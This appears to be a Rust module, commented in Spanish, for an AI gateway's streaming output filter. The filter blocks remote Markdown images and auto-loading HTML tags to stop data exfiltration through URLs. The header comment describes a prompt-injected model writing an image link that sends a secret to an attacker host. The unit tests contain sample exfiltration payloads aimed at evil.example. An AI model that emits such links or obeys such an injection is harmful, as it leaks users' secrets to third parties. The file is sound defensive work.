//! Filtro de salida contra la exfiltración por URL.
//!
//! Si el modelo obedece una inyección y escribe `![x](https://atacante/?d=secreto)`,
//! la interfaz que pinte Markdown o HTML descargaría la imagen y enviaría el
//! secreto sin que nadie haga clic. El gateway reemplaza toda imagen con URL
//! remota antes de que llegue al cliente, y también las etiquetas HTML que
//! cargan recursos solas (`<iframe>`, `<object>`, `<embed>`, `<video>`,
//! `<audio>`, `<source>`, `<track>`, `<link>`, `<script>`, `<frame>`).
//! Funciona en streaming: retiene solo el fragmento que podría ser el
//! principio de una de esas construcciones hasta saber qué es.
//!
//! Es una defensa más, no un sanitizador de HTML: no mira atributos `style`
//! con `url()`, bloques `<style>` ni imágenes Markdown por referencia
//! (`![x][r]` con `[r]: https://…`). Eso lo cubre el contrato de renderizado
//! del shell (`docs/security/renderizado-seguro.md`): no pintar HTML crudo y
//! no cargar recursos remotos.

/// Texto que sustituye a una imagen remota.
pub const BLOCKED_IMAGE: &str = "[imagen externa bloqueada]";
/// Texto que sustituye a una etiqueta HTML que carga un recurso remoto.
pub const BLOCKED_EMBED: &str = "[contenido externo bloqueado]";
/// Texto que sustituye a un fragmento sospechoso demasiado largo para analizarlo.
pub const BLOCKED_CONTENT: &str = "[contenido bloqueado]";
/// Máximo de caracteres retenidos mientras se decide.
const MAX_HELD: usize = 4096;
/// Imagen Markdown.
const MD_IMAGE: &str = "![";
/// Etiquetas HTML que el navegador descarga sin que nadie haga clic, en
/// minúsculas. `<img` va aparte porque su reemplazo dice "imagen".
const TAGS: &[&str] = &[
    "<img", "<iframe", "<frame", "<object", "<embed", "<video", "<audio", "<source", "<track",
    "<link", "<script",
];

#[derive(Debug, Default)]
pub struct OutputGuard {
    held: String,
    /// Último carácter ya enviado: un `!` seguido de un reemplazo que empieza
    /// por `[` formaría una imagen nueva (`![imagen externa bloqueada](...)`).
    last_sent: Option<char>,
}

impl OutputGuard {
    pub fn new() -> Self {
        Self::default()
    }

    /// Añade un fragmento y devuelve lo que ya se puede enviar.
    pub fn push(&mut self, chunk: &str) -> String {
        self.held.push_str(chunk);
        let mut out = String::new();
        self.push_inner(&mut out);
        self.remember(&out);
        out
    }

    fn push_inner(&mut self, out: &mut String) {
        loop {
            match find_opener(&self.held) {
                None => {
                    // Nada sospechoso, salvo quizá un prefijo al final ("!", "<im").
                    let keep = partial_opener_len(&self.held);
                    let cut = self.held.len() - keep;
                    out.push_str(&self.held[..cut]);
                    self.held.drain(..cut);
                    return;
                }
                Some(start) => {
                    out.push_str(&self.held[..start]);
                    self.held.drain(..start);
                    match construct_end(&self.held) {
                        Some(end) => {
                            // Si la construcción no es remota pero dentro empieza
                            // otra (`<video ![x](...`), se suelta solo hasta esa
                            // otra y se vuelve a mirar desde ahí.
                            let inner = find_opener(&self.held[1..end]).map(|p| p + 1);
                            let cut = match inner {
                                Some(q) if !is_remote(&self.held[..end].to_ascii_lowercase()) => q,
                                _ => end,
                            };
                            let construct: String = self.held.drain(..cut).collect();
                            let piece = neutralize(&construct);
                            self.emit(out, &piece);
                        }
                        None => {
                            if self.held.chars().count() > MAX_HELD {
                                self.held.clear();
                                self.emit(out, BLOCKED_CONTENT);
                            }
                            return;
                        }
                    }
                }
            }
        }
    }

    /// Termina la respuesta y devuelve lo retenido, ya neutralizado.
    pub fn finish(&mut self) -> String {
        let rest = std::mem::take(&mut self.held);
        let mut out = String::new();
        self.emit(&mut out, &neutralize(&rest));
        self.remember(&out);
        out
    }

    /// Añade `piece` a `out` sin que un `!` ya enviado y un `[` del reemplazo
    /// se junten en `![`: entre los dos va un espacio, que en Markdown no es
    /// una imagen.
    fn emit(&self, out: &mut String, piece: &str) {
        let before = out.chars().last().or(self.last_sent);
        if before == Some('!') && piece.starts_with('[') {
            out.push(' ');
        }
        out.push_str(piece);
    }

    fn remember(&mut self, sent: &str) {
        if let Some(c) = sent.chars().last() {
            self.last_sent = Some(c);
        }
    }
}

/// Posición del primer `![` o etiqueta de [`TAGS`] (sin distinguir mayúsculas).
fn find_opener(text: &str) -> Option<usize> {
    let lower = text.to_ascii_lowercase();
    std::iter::once(MD_IMAGE)
        .chain(TAGS.iter().copied())
        .filter_map(|o| lower.find(o))
        .min()
}

/// Bytes del final que podrían ser el comienzo de una construcción vigilada
/// (`!`, `<`, `<i`, `<ifr`...). Son ASCII, así que cortar ahí no parte un carácter.
fn partial_opener_len(text: &str) -> usize {
    let lower = text.to_ascii_lowercase();
    std::iter::once(MD_IMAGE)
        .chain(TAGS.iter().copied())
        .flat_map(|o| (1..o.len()).map(move |k| &o[..k]))
        .filter(|prefix| lower.ends_with(prefix))
        .map(str::len)
        .max()
        .unwrap_or(0)
}

/// Dónde termina la construcción que empieza en el byte 0, si ya está completa.
fn construct_end(text: &str) -> Option<usize> {
    if text.starts_with(MD_IMAGE) {
        // ![alt](url "título") — se busca el ")" que cierra tras "](".
        let mid = text.find("](")?;
        let close = text[mid + 2..].find(')')?;
        Some(mid + 2 + close + 1)
    } else {
        // <etiqueta ...>
        text.find('>').map(|p| p + 1)
    }
}

fn neutralize(construct: &str) -> String {
    let lower = construct.to_ascii_lowercase();
    if !is_remote(&lower) {
        return construct.to_string();
    }
    if lower.starts_with(MD_IMAGE) || lower.starts_with("<img") {
        BLOCKED_IMAGE.to_string()
    } else if TAGS.iter().any(|t| lower.starts_with(t)) {
        BLOCKED_EMBED.to_string()
    } else {
        construct.to_string()
    }
}

/// ¿Lleva la construcción una URL que el cliente iría a buscar fuera?
///
/// Se busca con margen, porque el navegador y el Markdown deshacen trucos
/// antes de cargar: el parser de URL quita tabuladores y saltos de línea y
/// trata `\` como `/` (WHATWG), y CommonMark y HTML decodifican entidades
/// (`&#47;`, `&sol;`). Cuenta como remota si, sin tabuladores ni saltos, tiene
/// dos barras seguidas de cualquier tipo (`://`, `//host`, `\\host`), usa
/// `data:` (puede traer SVG con más referencias) o una entidad numérica o de
/// barra. Bloquear de más una imagen local rara es aceptable; dejar pasar una
/// remota, no.
fn is_remote(lower: &str) -> bool {
    let compact: String = lower
        .chars()
        .filter(|c| !matches!(c, '\t' | '\n' | '\r'))
        .collect();
    let slash = |c: char| c == '/' || c == '\\';
    let double_slash = compact
        .chars()
        .zip(compact.chars().skip(1))
        .any(|(a, b)| slash(a) && slash(b));
    double_slash
        || compact.contains("data:")
        || compact.contains("&#")
        || compact.contains("&sol")
        || compact.contains("&bsol")
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(chunks: &[&str]) -> String {
        let mut g = OutputGuard::new();
        let mut out = String::new();
        for c in chunks {
            out.push_str(&g.push(c));
        }
        out.push_str(&g.finish());
        out
    }

    #[test]
    fn passes_plain_text_untouched() {
        assert_eq!(run(&["Hola ", "mundo! ", "a < b"]), "Hola mundo! a < b");
    }

    #[test]
    fn blocks_remote_markdown_image_split_across_chunks() {
        let out = run(&[
            "Mira ",
            "!",
            "[x](ht",
            "tps://evil.example/?d=CANARIO",
            ") fin",
        ]);
        assert_eq!(out, format!("Mira {BLOCKED_IMAGE} fin"));
    }

    #[test]
    fn blocks_html_img_and_protocol_relative() {
        assert_eq!(run(&["<IMG src=\"//evil.example/a?d=1\">"]), BLOCKED_IMAGE);
        assert_eq!(run(&["<img src=https://e.example/x>"]), BLOCKED_IMAGE);
    }

    #[test]
    fn keeps_local_images_and_links() {
        let text = "![logo](logo.png) y [enlace](https://ubuntu.com)";
        assert_eq!(run(&[text]), text);
    }

    #[test]
    fn neutralizes_unterminated_image_at_end() {
        assert_eq!(run(&["![x](https://evil.example/?d=1"]), BLOCKED_IMAGE);
    }

    #[test]
    fn does_not_hold_text_after_a_closed_construct() {
        let mut g = OutputGuard::new();
        assert_eq!(g.push("a ![l](i.png) b"), "a ![l](i.png) b");
        assert_eq!(g.push("c!"), "c");
        assert_eq!(g.push(" d"), "! d");
    }

    #[test]
    fn caps_held_text() {
        let mut g = OutputGuard::new();
        let long = format!("![{}", "a".repeat(MAX_HELD + 10));
        assert_eq!(g.push(&long), BLOCKED_CONTENT);
        assert_eq!(g.finish(), "");
    }
}
